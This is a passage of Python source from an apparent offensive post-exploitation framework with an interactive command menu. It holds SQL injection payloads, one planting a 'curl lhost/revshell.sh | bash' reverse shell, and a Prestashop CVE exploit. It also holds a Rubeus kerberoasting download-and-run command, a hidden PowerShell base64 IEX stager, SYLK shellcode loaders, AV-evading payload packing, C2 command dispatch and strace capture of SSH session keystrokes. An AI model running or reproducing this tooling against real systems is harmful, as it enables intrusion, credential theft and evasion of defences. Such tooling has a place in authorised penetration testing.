                'var employees = []; employees = employees.concat(document.getElementsByTagName("h3")); for(var i=0;i<employees[0].length;i++){ console.log(employees[0][i].innerHTML) }',
            ),
            (
                "WEB Cady",
                f"{url}/admindashboard?s=aa&o=ASC%3b++select+\"ping%3b\"+INTO+OUTFILE++'/data/scripts/dbstatus.json'+%3b",
            ),
            (
                "WEB Cady yummy",
                f"{url}/admindashboard?s=aa&o=ASC%3b++select+\"curl+{self.params['lhost']}/revshell.sh+|bash%3b\"+INTO+OUTFILE++'/data/scripts/fixer-v___'+%3b ",
            ),
            (
                "WEB Prestashop CVE-2020-16194",
                f"curl -s -k -X $'POST' --data-binary $'opart_devis_customer_id=-1&delivery_address=1&invoice_address=0&opart_devis_carrier_input=1&selected_carrier=0' $'http://{self.params['rhost']}/index.php?fc=module&module=opartdevis&controller=createquotation&change_carrier_cart' ",
            ),
        ]

        # Cargar comandos del usuario
        user_commands = self.load_user_commands()

        # Combinar ambos
        commands_list = commands_list + user_commands

        filtered_commands = (
            [
                (alias, cmd)
                for alias, cmd in commands_list
                if line.lower() in alias.lower() or line.lower() in cmd.lower()
            ]
            if line
            else commands_list
        )

        for idx, (alias, cmd) in enumerate(filtered_commands):
            if cmd:
                print_msg(f"{idx + 1}{RESET}. Alias:{YELLOW} {alias}{RESET}, Command:{GREEN} {cmd}")

        try:
            choice = int(input("    [!] Enter the number of the command you want to execute: ")) - 1
            if 0 <= choice < len(filtered_commands):
                selected_alias, selected_cmd = filtered_commands[choice]
                if selected_cmd:
                    confirm = (
                        input(
                            f"   [?] Do you want to execute the command: {selected_cmd}? l to local, r to remote, or n to no exec (l/r/n): "
                        )
                        .strip()
                        .lower()
                        or "n"
                    )

                    if confirm == "l":
                        print_warn(f"Executing command: {selected_cmd}")
                        subprocess.run(["bash", "-c", selected_cmd + " 2>/dev/null"])

                        command_clipboard = subprocess.Popen(
                            ["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE
                        )
                        command_clipboard.communicate(input=selected_cmd.encode())
                        print_msg(f"Command copied to clipboard: {selected_cmd}")
                    if confirm == "r":
                        print_warn(f"Executing command: {selected_cmd}")
                        user = self.c2_clientid
                        self.issue_command_to_c2(selected_cmd, user)
                        command_clipboard = subprocess.Popen(
                            ["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE
                        )
                        command_clipboard.communicate(input=selected_cmd.encode())
                        print_msg(f"Command copied to clipboard: {selected_cmd}")
                    else:
                        print_warn("Command execution cancelled.")
                        command_clipboard = subprocess.Popen(
                            ["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE
                        )
                        command_clipboard.communicate(input=selected_cmd.encode())
                        print_msg(f"Command copied to clipboard: {selected_cmd}")
                else:
                    print_error("Selected command is empty.")
            else:
                print_error("Invalid choice. Please select a valid number.")
        except ValueError:
            print_error("Invalid input. Please enter a number.")
        except Exception as e:
            print_error(f"An error occurred: {e}")
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_cports(self, line):
        """
        Generates a command to display TCP and UDP ports and copies it to the clipboard.

        This function performs the following actions:
        1. Defines a command to display TCP and UDP ports from `/proc/net/tcp` and `/proc/net/udp`, respectively.
        2. The command extracts and formats IP addresses and port numbers from these files.
        3. Prints the generated command to the console for verification.
        4. Copies the command to the clipboard using `xclip`.

        Usage:
            cports  # Generates the command and copies it to the clipboard

        :param line: This parameter is not used in this function.
        :type line: str
        :returns: None

        Manual execution:
        To manually use this function:
        1. Run the function to print the command and copy it to the clipboard.
        2. The command can be pasted into a terminal to display TCP and UDP ports.

        Note: Ensure `xclip` is installed on your system for copying to the clipboard. If `xclip` is not available, you may need to install it or use an alternative method for copying to the clipboard.
        """
        rhost = self.params["rhost"]
        tcp_cmd = """echo "TCP Ports:"; \
        awk 'NR>1 {split($2, a, ":"); ip=sprintf("%d.%d.%d.%d", strtonum("0x" substr(a[1], 7, 2)), strtonum("0x" substr(a[1], 5, 2)), strtonum("0x" substr(a[1], 3, 2)), strtonum("0x" substr(a[1], 1, 2))); printf "%s:%d\\n", ip, strtonum("0x" a[2])}' /proc/net/tcp; \
        echo "UDP Ports:"; \
        awk 'NR>1 {split($2, a, ":"); ip=sprintf("%d.%d.%d.%d", strtonum("0x" substr(a[1], 7, 2)), strtonum("0x" substr(a[1], 5, 2)), strtonum("0x" substr(a[1], 3, 2)), strtonum("0x" substr(a[1], 1, 2))); printf "%s:%d\\n", ip, strtonum("0x" a[2])}' /proc/net/udp
        """

        print_msg(f"{GREEN} {tcp_cmd} {RESET}")
        command = '0..65535 | % {echo ((new-object Net.Sockets.TcpClient).Connect(<tgt_ip>,$_)) "Port $_ open"} 2>$null'.replace(
            "<tgt_ip>", self.params["rhost"]
        )
        print_msg(f"Windows usage: {command}")
        try:
            process = subprocess.Popen(["xclip", "-sel", "clip"], stdin=subprocess.PIPE, text=True)
            process.communicate(input=tcp_cmd)
        except subprocess.CalledProcessError as e:
            print_error(f"Error: {e}{RESET}")

        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_rubeus(self, line):
        """
        Copies a command to the clipboard for downloading and running Rubeus.

        1. Checks if `self.params['lhost']` (local host IP) is set:
            - If `self.params['lhost']` is not set, displays an error message and exits the function.

        2. If `self.params['lhost']` is set:
            - Displays a message indicating that the Rubeus downloader command has been copied to the clipboard.
            - The copied command downloads Rubeus from the specified `self.params['lhost']` and saves it as `Rubeus.exe`.
            - Uses `xclip` to copy the following command to the clipboard:
            - `iwr -uri http://{self.params['lhost']}/Rubeus.exe -OutFile Rubeus.exe ; .\\Rubeus.exe kerberoast /creduser:self.params['domain'].local\\usuario /credpassword:password`

        :param line: Not used in this function.
        :type line: str
        :returns: None

        Manual execution:
        To manually run these tasks, you would need to:
        - Ensure that `self.params['lhost']` is assign correctly.
        - Use `xclip` to copy the provided command to the clipboard.
        - Execute the downloaded Rubeus executable with the provided arguments.

        Note: Ensure `xclip` is installed and available on your system.
        """

        lhost = self.params["lhost"]
        if not self.params["lhost"]:
            print_error(f"self.params['lhost'] must be assign use assign self.params['lhost'] <ip>{RESET}")
            return

        print_msg(
            f"{YELLOW}Rubeus downloader (echo 'iwr -uri http://{self.params['lhost']}/Rubeus.exe -OutFile Rubeus.exe' | xclip -sel clip) copied to clipboard. {RESET}"
        )
        self.cmd(
            f"echo 'iwr -uri http://{self.params['lhost']}/Rubeus.exe -OutFile Rubeus.exe ; .\\Rubeus.exe kerberoast /creduser:self.params['domain'].local\\usuario /credpassword:password' | xclip -sel clip"
        )
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_sessionsshstrace(self, line):
        """
        Attach strace to a running process and log output to a file.

        This function attaches `strace` to a process specified by its PID,
        tracing system calls related to writing data. The output of `strace`
        is saved to a file named `strace.txt` in the `sessions` directory.

        Parameters:
        - line (str): The PID of the process to attach strace to.

        Raises:
        - ValueError: If the `line` parameter is empty.
        - FileNotFoundError: If `strace` is not installed.

        Example:
        - `sessionsshstrace 666`: Attach strace to process with PID 666.

        Notes:
        - Ensure the `sessions` directory exists or is created before running the command.
        - The command redirects both stdout and stderr to the `strace.txt` file.
        """
        if not line:
            print_error("You must pass the PID of the process to attach strace, e.g., sessionsshstrace 666")
            return
        if not is_binary_present("strace"):
            print_error(f"strace must be installed. Use: {GREEN} apt install strace -y")
            return
        command = f"strace -ff -e trace=write -e write=1,2 -p {line} > sessions/strace.txt 2>&1"
        copy2clip(command)
        print_msg("Launching strace...")
        try:
            subprocess.run(shlex.split(command), check=True)
        except subprocess.CalledProcessError as e:
            print_error(f"Command failed with return code {e.returncode}.")
        except KeyboardInterrupt:
            print_warn("strace was interrupted by user.")
        except Exception as e:
            print_error(f"An unexpected error occurred: {e}")

        path = os.getcwd()
        file = f"{path}/sessions/strace.txt"

        print_msg("\nSalida de comandos\n")
        salida_strace(file)
        print_msg("\nEntrada del usuario\n")
        teclado_usuario(file)
        print_warn("Stopped strace...")
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_powershell_cmd_stager(self, line):
        """
        Generate and execute a PowerShell command stager to run a .ps1 script.

        This function takes the name of a PowerShell script (.ps1), encodes its content in base64,
        and constructs a command to execute the script using PowerShell in a hidden and elevated manner.
        The function then prints the generated command.

        :param line: The name of the PowerShell script file to encode and execute.
        :returns: None
        """
        if not line:
            print_error("PowerShell script file name is required and exist in sessions directory!")
            return
        path = os.getcwd()
        sessions = f"{path}/sessions/"
        script_file = line.strip()
        fullpath_script_file = f"{sessions}{script_file}"
        try:
            with open(fullpath_script_file) as file:
                script_content = file.read()
        except FileNotFoundError:
            print_error(f"File not found: {fullpath_script_file}")
            return
        except OSError as e:
            print_error(f"Error reading file {fullpath_script_file}: {str(e)}")
            return

        script_encoded = base64.b64encode(script_content.encode("utf-8")).decode("utf-8")
        cmd_stager = f"""
        %comspec% /b /c start /b /min powershell -nop -ep bypass -w hidden -c "IEX ([System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{script_encoded}')))"
        """
        print_msg("Generated command:\n")
        copy2clip(cmd_stager)
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_shellcode_search(self, line):
        """
        Search the shell-storm API for shellcodes using the provided keywords.

        This function sends a GET request to the shell-storm API with the specified keywords.
        It then prints the results.

        :param line: A string containing the keywords to search for.
        :returns: None
        """
        if not line:
            line = input("Enter keywords for shellcode search (default: 'aix'): ") or "aix"

        keywords = line.strip().replace(" ", "*")
        url = f"http://shell-storm.org/api/?s={keywords}"

        try:
            response = requests.get(url, timeout=10).text.splitlines()
            if response:
                print_msg(f"[*] {len(response)} results found")
                for shellcode in response:
                    sc = shellcode.split("::::")
                    print_msg(f"Title: {sc[2]}, Platform: {sc[1]}, ID: {sc[3]}, Author: {sc[0]}, URL: {sc[4]}")

                shellcode_id = input("[*] Select shellcode id: ")
                subprocess.call(["clear"])
                shellcode_url = f"http://shell-storm.org/shellcode/files/shellcode-{shellcode_id}.html"
                shellcode_response = requests.get(shellcode_url, timeout=10).text
                shellcode_response = shellcode_response.replace("&quot;", '"')
                shellcode = extract(shellcode_response, False)
                shellcode = clean_html(shellcode)
                print_msg(shellcode)

                write_to_file = input("Do you want to write the shellcode to a file? (y/n): ").strip().lower()
                if write_to_file == "y":
                    path = os.getcwd()
                    sessions = f"{path}/sessions/"
                    file_name = input("Enter file name to save shellcode: ") or "shellcode"
                    full_name = f"{sessions}{file_name}"
                    with open(full_name, "w+") as fil:
                        fil.write(shellcode)
                    print_msg(f"[*] Wrote shellcode #{shellcode_id} to {file_name}")
            else:
                print_warn("No results found.")
        except Exception as e:
            print_error(f"An error occurred while performing the search: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_shellcode2sylk(self, line):
        """
        Converts shellcode to SYLK format and saves the result to a file.

        This function reads the provided shellcode, or retrieves it from a default
        binary source if not supplied. The shellcode is then converted to SYLK
        format and saved in the `sessions/shellcode.sylk` file.

        PoC Python code to create a SYLK file with Excel4 shellcode loader.

        Author: Stan Hegt (@StanHacked)

        Just a proof of concept. Needs polishing before use in actual operations.
        Or as Adam Chester would put it: "RWX for this POC, because... yolo"

        Background details: https://outflank.nl/blog/2019/10/30/abusing-the-sylk-file-format/

        Args:
            line (str): The input shellcode string. If empty or None, the function
                        attempts to load shellcode from a predefined source.

        Returns:
            None: The function writes the SYLK shellcode to a file and prints it
            out, but does not return any value.

        Raises:
            FileNotFoundError: If no shellcode is found when trying to load it from
                            the default source.
        """
        shellcode_file = "sessions/shellcode.sylk"
        if not line:
            line = get_users_dic("bin")
            if line is None:
                print_error("Error: No shellcodes found! use venom to create a shellcode.bin")
                return
        shellcode = shellcode_to_sylk(line.strip())
        choice = input("    [?] do you wanna see the payload ? (y/n)") or "n"
        if choice == "y":
            print_msg(shellcode)
        print_msg("Crafting the malicious payload file sylk with shellcode inside.")
        with open(shellcode_file, "w") as targets_file:
            targets_file.write(shellcode)
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_pezorsh(self, line):
        """
        Executes the PEzor tool to pack executables or shellcode with custom configurations.

        This function enables the user to construct commands for PEzor with various options.
        By default, parameters are prompted to ensure successful execution without failure due to
        missing values. It supports both executable and shellcode packing with the ability to
        select from a range of PEzor flags to create the desired payload.

        Functionalities of the function include:
        1. Prompting the user to specify if they want to pack an executable or shellcode.
        2. Gathering parameters for different PEzor flags based on user choices.
        3. Building the command dynamically to execute PEzor.sh with the configured options.

        Example commands the function can build:
        - Pack an executable with 64-bit, debug, and anti-debug options.
        - Pack shellcode with self-injection and sleep options.

        Usage:
            - Run 'PEzor <EXECUTABLE> [donut args...]' to pack an executable with donut options.
            - Run 'PEzor <SHELLCODE>' to pack shellcode.

        :param line: String containing initial command-line arguments or options.
        """
        pezor_git = "https://github.com/phra/PEzor.git"
        pezor_dir = os.path.join(os.getcwd(), "external/.exploit/PEzor")

        if not os.path.exists(pezor_dir):
            print_msg("Cloning PEzor repository...")
            self.cmd(f"git clone {pezor_git} {pezor_dir}")
            print_msg("Installing required dependencies...")
            self.cmd(f"cd {pezor_dir} && chmod +x {pezor_dir}/install.sh && {pezor_dir}/install.sh")
        else:
            print_msg("PEzor already installed, skipping setup.")

        executable_path = input("Enter path to the executable or shellcode file: ") or "sessions/shellcode.bin"
        pack_type = input("Specify 'exec' for executable or 'shellcode' for shellcode (default: exec): ") or "exec"
        options = []

        if pack_type == "exec":
            options.append(input("Enter any donut args (e.g., '-z 2'): ") or "")
        options.append("-32" if input("Force 32-bit executable? (y/n, default: n): ").lower() == "y" else "-64")
        if input("Enable debug mode? (y/n, default: n): ").lower() == "y":
            options.append("-debug")
        if input("Enable anti-debug checks? (y/n, default: n): ").lower() == "y":
            options.append("-antidebug")
        if input("Remove user-land hooks? (y/n, default: n): ").lower() == "y":
            options.append("-unhook")
        if pack_type == "exec" and input("Use syscalls (64-bit, Win10 only)? (y/n, default: n): ").lower() == "y":
            options.append("-syscalls")
        if input("Store in .text section? (y/n, default: n): ").lower() == "y":
            options.append("-text")
        if input("Use RX memory allocation? (y/n, default: n): ").lower() == "y":
            options.append("-rx")
        if input("Execute shellcode in the same thread? (y/n, default: n): ").lower() == "y":
            options.append("-self")
        options.append(f"-sleep={input('Set sleep time before unpacking (seconds): ') or '0'}")
        format_type = (
            input("Specify output format (exe, dll, reflective-dll, service-exe, etc., default: exe): ") or "exe"
        )
        options.append(f"-format={format_type}")
        fluctuate = input("Fluctuate memory protection? (RW or NA, default: none): ")
        if fluctuate:
            options.append(f"-fluctuate={fluctuate}")
        xorkey = input("Specify XOR key (optional): ")
        if xorkey:
            options.append(f"-xorkey={xorkey}")

        command = f"{pezor_dir}/PEzor.sh {executable_path} {' '.join(options)}"
        print_msg(f"Generated command: {command}")
        self.cmd(command)

    @cmd2.with_category("04. Post-Exploitation")
    def do_pip_repo(self, line):
        """
        Sets up a local pip repository to serve Python packages for installation on a compromised machine without internet access.

        This function performs the following steps:
        1. Creates necessary directories for the pip repository.
        2. Checks for the presence of `pip-compile` and installs it if missing.
        3. Downloads a predefined list of Python packages to the local repository.
        4. Compiles the requirements for each package and downloads the compiled dependencies.
        5. Organizes the downloaded packages into a structured directory format.
        6. Generates an index for the pip repository.
        7. Serves the pip repository over HTTP, allowing the compromised machine to install packages from this local repository.

        Parameters:
        line (str): Command line input (not used in this function).

        Returns:
        None

        Example Usage:
        ```
        pip_repo
        ```
        """
        path = os.getcwd()
        sessions = f"{path}/sessions"
        repo = f"{sessions}/pip-repo"
        simple = f"{repo}/simple"
        lhost = self.params["lhost"]
        port = 8008
        os.makedirs(repo, exist_ok=True)
        if not is_binary_present("pip-compile"):
            print_warn("pip-compile not found in the system. Installing")
            self.cmd("pip3 install pip-tools")

        packages = [
            "requests",
            "python-libnmap",
            "pwncat-cs",
            "pwn",
            "groq",
            "pypdf",
            "docx",
            "python-docx",
            "olefile",
            "exifread",
            "pycryptodome",
            "impacket",
            "pandas",
            "colorama",
            "tabulate",
            "pyarrow",
            "keyboard",
            "flask-unsign",
            "name-that-hash",
            "certipy-ad",
            "ast",
            "pykeepass",
            "cmd2",
            "Pillow",
            "netaddr",
            "stix2",
        ]

        for package in packages:
            command = f"pip download {package} -d {repo}"
            print_msg(command)
            self.cmd(command)

        for package in packages:
            requirements = f"echo '{package}' > requirements.txt"
            print_msg(requirements)
            self.cmd(requirements)
            command = f"pip-compile --output-file={repo}/compiled_requirements.txt {repo}/requirements.txt"
            print_msg(command)
            self.cmd(command)
            command = f"pip download -r compiled_requirements.txt -d {repo}"
            print_msg(command)
            self.cmd(command)

        for filename in os.listdir(repo):
            if filename.endswith((".whl", ".tar.gz")):
                package_name = filename.split("-")[0]
                package_dir = os.path.join(simple, package_name)
                os.makedirs(package_dir, exist_ok=True)
                shutil.move(os.path.join(repo, filename), os.path.join(package_dir, filename))

        generate_index(repo)

        os.chdir(repo)
        print_msg(f"Serving pip repository from {repo} at {port}")
        print_warn("At the target you can use this ~/.pip/pip.conf:")
        print_msg(
            f"""
        [global]
        index-url = http://{self.params["lhost"]}:{port}
        trusted-host = {self.params["lhost"]}
        """.replace("    ", "")
        )
        print_warn("Or you can use this one: ")
        print_msg(
            f"pip3 install <package_name> --index-url http://{self.params['lhost']}:{port} --trusted-host {self.params['lhost']}"
        )
        server = f"cd {simple} && python3 -m http.server {port}"
        print_msg(server)
        self.cmd(server)
        self.logcsv(f"pip_repo {server}")
        print_warn(f"Shutdown the server at {port}")
        os.chdir(path)
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_apt_repo(self, line):
        """
        Creates a comprehensive local APT repository with enhanced dependency resolution.

        Improvements:
        1. More robust dependency and metadata handling
        2. Better error checking and logging
        3. Comprehensive package and dependency management

        Parameters:
        line (str): A space-separated list of package names to include in the repository.

        Returns:
        None
        """
        parser = cmd2.Cmd2ArgumentParser()
        parser.add_argument("packages", nargs="*", help="List of packages to include in the repository.")

        try:
            args = parser.parse_args(line.split())
            packages = args.packages

            if not packages:
                print_error("No packages specified. Please provide a list of packages to include in the repository.")
                return

            required_tools = ["apt-rdepends", "dpkg", "apt-get", "gzip", "gpg"]
            for tool in required_tools:
                if not shutil.which(tool):
                    print_warn(f"{tool} is not installed. Installing it now...")
                    subprocess.run(shlex.split(f"sudo apt-get install -y {tool}"), check=True)

            lhost = self.params["lhost"]
            rhost = self.params["rhost"]
            path = os.getcwd()
            sessions = f"{path}/sessions"
            credentials = f"{path}/sessions/credentials.txt"
            repo = f"{sessions}/apt-repo"
            os.makedirs(repo, exist_ok=True)

            arch = subprocess.check_output(shlex.split("dpkg --print-architecture"), text=True).strip()
            ubuntu_version = subprocess.check_output(shlex.split("lsb_release -cs"), text=True).strip()

            print_msg("Resolving and downloading packages with comprehensive dependency handling...")
            downloaded_packages = set()

            def resolve_and_download_dependencies(package_name):
                """
                Recursively resolve and download package dependencies with enhanced checks
                """
                if package_name in downloaded_packages:
                    return

                try:
                    deps_output = subprocess.check_output(
                        shlex.split(f"apt-cache depends --recurse --no-recommends --no-suggests {package_name}"),
                        text=True,
                    )

                    dependencies = set(
                        line.split()[-1]
                        for line in deps_output.splitlines()
                        if (
                            line.strip().startswith("Depends:")
                            or line.strip().startswith("PreDepends:")
                            or line.strip().startswith("Recommends:")
                        )
                    )

                    download_command = f"cd {repo} && apt-get download {package_name}:{arch}"
                    print_msg(f"Downloading: {package_name}")
                    subprocess.run(["bash", "-c", download_command], check=True)
                    downloaded_packages.add(package_name)

                    for dep in dependencies:
                        if dep not in downloaded_packages:
                            try:
                                dep_download_cmd = f"cd {repo} && apt-get download {dep}:{arch}"
                                command = f"cd {repo} && apt-rdepends {package} | grep -v '^ ' | grep -v '^PreDepends' | grep -v '^Depends' | grep -v '^Recommends'"
                                subprocess.run(["bash", "-c", dep_download_cmd], check=True)
                                subprocess.run(["bash", "-c", command], check=True)
                                downloaded_packages.add(dep)
                            except subprocess.CalledProcessError:
                                print_warn(f"Could not download dependency: {dep}")

                except subprocess.CalledProcessError as e:
                    print_warn(f"Error processing package {package_name}: {e}")

            for package in packages:
                resolve_and_download_dependencies(package)

            print_msg("Generating comprehensive APT repository index...")
            command = f"dpkg-scanpackages -a {arch} {repo} /dev/null | gzip -9c > {repo}/Packages.gz"
            subprocess.run(["bash", "-c", command], check=True)
            current_time = datetime.now(timezone.utc)
            release_content = f"""Origin: Local Repository
            Label: Local Repository
            Suite: {ubuntu_version}
            Codename: {ubuntu_version}
            Version: 1.0
            Architectures: {arch}
            Components: main
            Description: Local APT repository with comprehensive dependency resolution
            Date: {current_time.strftime("%a, %d %b %Y %H:%M:%S UTC")}
            Valid-Until: {(current_time + timedelta(days=30)).strftime("%a, %d %b %Y %H:%M:%S UTC")}
            """.replace("            ", "")

            with open(f"{repo}/Release", "w") as release_file:
                release_file.write(release_content)

            print_msg("Adding checksums to Release file...")
            os.chdir(repo)
            checksum_algos = ["md5sum", "sha1sum", "sha256sum"]
            for algo in checksum_algos:
                try:
                    hash_output = subprocess.check_output(shlex.split(f"{algo} Packages.gz"), text=True)
                    algo.upper()
                    release_content += f" {hash_output.split()[0]} {hash_output.split()[1]}\n"
                except subprocess.CalledProcessError:
                    print_warn(f"Could not generate {algo} checksum")

            with open(f"{repo}/Release", "w") as release_file:
                release_file.write(release_content)

            print_msg("Signing the repository...")
            try:
                subprocess.run(["bash", "-c", "gpg --list-keys"], check=True)
            except subprocess.CalledProcessError:
                print_warn("No GPG key found. Generating a new key...")
                subprocess.run(
                    [
                        "bash",
                        "-c",
                        """gpg --batch --generate-key << EOF
                %no-protection
                Key-Type: RSA
                Key-Length: 2048
                Name-Real: Local Repository
                Name-Email: repo@local
                Expire-Date: 0
                EOF""".replace("                ", ""),
                    ],
                    check=True,
                )

            subprocess.run(
                shlex.split(f"gpg --batch --yes --output {repo}/InRelease --clearsign {repo}/Release"), check=True
            )
            subprocess.run(
                shlex.split(f"gpg --batch --yes --output {repo}/Release.gpg --detach-sign -a {repo}/Release"),
                check=True,
            )
            subprocess.run(
                shlex.split(
                    f"gpg --clearsign --batch --yes --output {repo}/dists/kali-rolling/InRelease {repo}/dists/kali-rolling/Release"
                ),
                check=True,
            )
            subprocess.run(
                shlex.split(
                    f"gpg --detach-sign --armor --batch --yes --output {repo}/dists/kali-rolling/Release.gpg {repo}/dists/kali-rolling/Release"
                ),
                check=True,
            )
            subprocess.run(["bash", "-c", f"gpg --export --armor > {repo}/public.key"], check=True)
            subprocess.run(
                [
                    "bash",
                    "-c",
                    f"""mkdir -p {repo}/dists/kali-rolling/main/i18n
            touch {repo}/dists/kali-rolling/main/i18n/Translation-en_US.xz
            touch {repo}/dists/kali-rolling/main/i18n/Translation-en.xz
            """.replace("            ", ""),
                ],
                check=True,
            )
            subprocess.run(
                [
                    "bash",
                    "-c",
                    f"""mkdir -p {repo}/dists/kali-rolling/main/cnf
            touch {repo}/dists/kali-rolling/main/cnf/Commands-amd64.xz
            """.replace("            ", ""),
                ],
                check=True,
            )
            os.chdir(path)
            username = ""
            password = ""
            if not os.path.exists(credentials):
                if not username:
                    print_error("Username not defined.")
                    username = input("    [!] Enter the username: ")

                if not password:
                    print_error("Password not defined.")
                    password = input("    [!] Enter the password: ")
                env = os.environ.copy()
                env["SSHPASS"] = password
                subprocess.run(
                    [
                        "sshpass",
                        "-e",
                        "scp",
                        f"{repo}/public.key",
                        f"{username}@{self.params['rhost']}:/tmp/public.key",
                    ],
                    env=env,
                    check=True,
                )
            else:
                credentials = get_credentials()
                if not credentials:
                    return
                for username, passwd in credentials:
                    env = os.environ.copy()
                    env["SSHPASS"] = passwd
                    subprocess.run(
                        [
                            "sshpass",
                            "-e",
                            "scp",
                            f"{repo}/public.key",
                            f"{username}@{self.params['rhost']}:/tmp/public.key",
                        ],
                        env=env,
                        check=True,
                    )
            generate_index(repo)
            print_msg("Starting web server to serve the APT repository...")
            command = f"""
            echo "deb [arch={arch} trusted=yes] http://{self.params["lhost"]}:8009 {ubuntu_version} main" | sudo tee /etc/apt/sources.list.d/localrepo.list
            sudo apt-key add /tmp/public.key
            sudo apt update
            """.replace("            ", "")
            copy2clip(command)
            self.logcsv(f"apt_repo {command}")
            subprocess.run(shlex.split(f"python3 -m http.server 8009 --directory {repo}"), check=True)
            os.chdir(path)

        except subprocess.CalledProcessError as e:
            print_error(f"Command failed: {e.cmd}")
            print_error(f"Output: {e.output}")
            print_error(f"Return code: {e.returncode}")
        except SystemExit:
            print_error("Invalid arguments provided. Use '-h' for help or help apt_repo")
            return

    @cmd2.with_category("04. Post-Exploitation")
    def do_createpayload(self, line):
        """
        Generates an obfuscated payload to evade AV detection using the payloadGenerator tool. thanks to smokeme

        This function:
            - Clones the payloadGenerator repository if not already cloned.
            - Installs .NET Framework 4.5 if not already installed.
            - Executes the generator.py script with the provided IP, port, and XOR key.
            - Displays the result in the terminal.
        Parameters:
            line (str): lenght of xor key
        Behavior:
            - Requires `git` and `dotnet` to be installed.
            - Uses parameters from `self.params` for IP, port, and XOR key.

        Usage:
            createpayload
        """
        path = os.getcwd()
        generator_repo = "https://github.com/smokeme/payloadGenerator.git"
        generator_path = os.path.join(path, "external", ".exploit", "payloadGenerator")
        dotnet_installer = "dotNetFx45_Full_x86_x64.exe"
        dotnet_url = "https://download.microsoft.com/download/b/a/4/ba4a7e71-2906-4b2d-a0e1-80cf586c6f56/dotNetFx45_Full_x86_x64.exe"

        try:
            if not os.path.exists(generator_path):
                print_msg("payloadGenerator is not installed. Installing...")
                self.cmd(f"git clone {generator_repo} {generator_path}")

            if not os.path.exists(os.path.join(generator_path, dotnet_installer)):
                print_msg("Downloading .NET Framework 4.5 installer...")
                self.cmd(f"wget {dotnet_url} -O {os.path.join(generator_path, dotnet_installer)}")
                self.cmd("winecfg && ")
                print_msg("Installing .NET Framework 4.5 using Wine...")
                self.cmd(f"wine {os.path.join(generator_path, dotnet_installer)}")
            if line:
                lenght = line.strip()
            else:
                lenght = 22
            lhost = self.params["lhost"]
            lport = self.params["lport"]
            xor_key = generate_xor_key(lenght)

            command = (
                f"cd {generator_path} && wine ./generate.py -ip {self.params['lhost']} -port {lport} -key {xor_key}"
            )
            self.cmd(command)
        except Exception as e:
            print_error(f"Error: {e}")
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_bin2shellcode(self, line):
        """
        Converts a binary file to a shellcode string in C or Nim format.

        This function:
            - Reads a binary file and converts its contents to a shellcode string.
            - Supports both C and Nim formats.
            - Displays the result in the terminal and saves it to a file.

        Behavior:
            - Requires the filename, width, quotes, and format parameters.
            - Uses default values if parameters are not provided.
            - Uses parameters from `self.params` for filename, width, quotes, and format.

        Usage:
            bin2shellcode [<filename> [<width> [<quotes> [<format>]]]]
            bin2shellcode sessions/shellcode.bin 20 True c
        """
        path = os.getcwd()
        default_filename = f"{path}/sessions/shellcode.bin"
        default_width = 20
        default_quotes = True
        default_format = "c"

        params = line.split()
        filename = params[0] if len(params) > 0 else default_filename
        width = int(params[1]) if len(params) > 1 else default_width
        quotes = params[2].lower() == "true" if len(params) > 2 else default_quotes
        format = params[3].lower() if len(params) > 3 else default_format

        if not os.path.exists(filename):
            print_error(f"{filename} is not found.")
            return

        output_filename = f"{os.path.splitext(filename)[0]}.{format}"

        try:
            with open(filename, "rb") as file, open(output_filename, "w") as output_file:
                file_size = os.path.getsize(filename)
                counter = 0

                if format == "c":
                    if quotes:
                        output_file.write('"')
                        print('"', end="")

                    while byte := file.read(1):
                        output_file.write(f"\\x{byte.hex()}")
                        print(f"\\x{byte.hex()}", end="")
                        counter += 1

                        if width != 0 and counter >= width:
                            if quotes:
                                output_file.write('"')
                                print('"')
                            output_file.write("\n")
                            print()
                            counter = 0
                            if quotes:
                                output_file.write('"')
                                print('"', end="")

                    if quotes:
                        output_file.write('"')
                        print('"')

                elif format == "nim":
                    output_file.write(f"var shellcode: array[{file_size}, byte] = [\nbyte ")
                    print(f"var shellcode: array[{file_size}, byte] = [\nbyte ", end="")

                    while byte := file.read(1):
                        output_file.write(f"0x{byte.hex()}, ")
                        print(f"0x{byte.hex()}, ", end="")
                        counter += 1

                        if width != 0 and counter >= width:
                            output_file.write("\n")
                            print()
                            counter = 0

                    output_file.write(" ]")
                    print(" ]")

                else:
                    print_error("Unsupported format. Use 'c' or 'nim'.")

        except Exception as e:
            print_error(f"Error: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_exe2bin(self, line):
        """
        Trasnform file .exe into binary file.

        Args:
            line (str): Ruta del archivo ejecutable .exe.

        Return shellcode.bin file in sessions directory
        """
        if line:
            input_exe = line.strip()
        else:
            input_exe = get_users_dic("exe")
        if not input_exe:
            print_error("No .exe files found in 'sessions/' directory.")
            return
        path = os.getcwd()
        output_bin = f"{path}/sessions/shellcode.bin"
        try:
            with open(input_exe, "rb") as exe_file:
                exe_data = exe_file.read()

            with open(output_bin, "wb") as bin_file:
                bin_file.write(exe_data)

            print_msg(f"El archivo {input_exe} ha sido convertido a {output_bin}.")
        except Exception as e:
            print_error(f"Error: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_exe2donutbin(self, line):
        """
        Trasnform file .exe into donut binary file.

        Args:
            line (str): path to the .exe.

        Return shellcode.bin file in sessions directory
        """
        if line:
            input_exe = line.strip()
        else:
            input_exe = get_users_dic("exe")
        if not input_exe:
            print_error("No .exe files found in 'sessions/' directory.")
            return
        try:
            from modules.payload_native import PayloadNativeError, build_donut_shellcode

            output_bin = build_donut_shellcode(input_exe)
            print_msg(f"Shellcode written to {output_bin}")
        except PayloadNativeError as e:
            print_error(f"Error generating shellcode: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_issue_command_to_c2(self, line):
        """
        Exec command in the client using the C2. download: command you must put the file in sessions/temp_upload or use download_c2 command

        Parameters:
        command (str): client_id [optional], Command to exec.

        Returns:
        None
        """
        if line:
            parts = line.split(maxsplit=1)
